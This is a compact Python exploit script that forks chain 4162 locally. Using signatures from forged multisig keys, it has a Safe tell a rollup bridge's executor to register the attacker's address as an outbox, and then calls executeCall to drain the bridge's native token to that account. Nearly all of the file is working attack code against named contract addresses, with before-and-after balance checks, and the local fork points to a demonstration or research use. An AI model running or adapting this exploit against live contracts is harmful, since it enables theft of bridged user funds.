# three forged keys put the attacker's account on chain 4162's rollup bridge as an outbox, and it pays him its own token. usage: sx.py PORT
import sys; from run import *
from shared2 import ME,b,say,res
from shared import setup
S='0xa4c325e25215c1fb2405eb28d81d2dfdbfc8d24c'; UE='0x44ec40d86b4643bd5110ed07be188f8473ad2d3a'; BR='0xa104c0426e95a5538e89131dbb4163d230c35f86'; T='0xbe9f61555f50dd6167f2772e9cf7519790d96624'
f=Fork(BLK,int(sys.argv[1])); setup(f,S); r=Run(f); f.rpc('anvil_setBalance',[ME,hex(10**20)]); q=b(f,T,BR); print('## chain 4162: Safe',S,'threshold',I[S][0],'of',len(I[S][1]),'keys used',len(keys(S)),flush=True)
say('bridge',BR,'its token','0x'+str(f.sc(BR,'nativeToken()'))[-40:],'held',q,'of a supply of',int(f.sc(T,'totalSupply()'),16)); pay=cd('executeCall(address,uint256,bytes)',(ME,q,b'')); say('before the order the attacker asks for it:',str(res(f.tx(ME,BR,pay)))[:120])
o=cd('executeCall(address,bytes)',(BR,hb(cd('setOutbox(address,bool)',(ME,True))))); sh=f.rpc('evm_snapshot',[]); z=r.ms(S,UE,o,short=True); f.rpc('evm_revert',[sh]); say('one key short',str(res(z))[:80]); x=r.ms(S,UE,o); say('the Safe has the executor name an outbox',res(x)); y=f.tx(ME,BR,pay); say('the outbox asks the bridge to pay',str(res(y))[:200],'| left',b(f,T,BR),'test account got',b(f,T,ME)); print('END',flush=True); f.close()
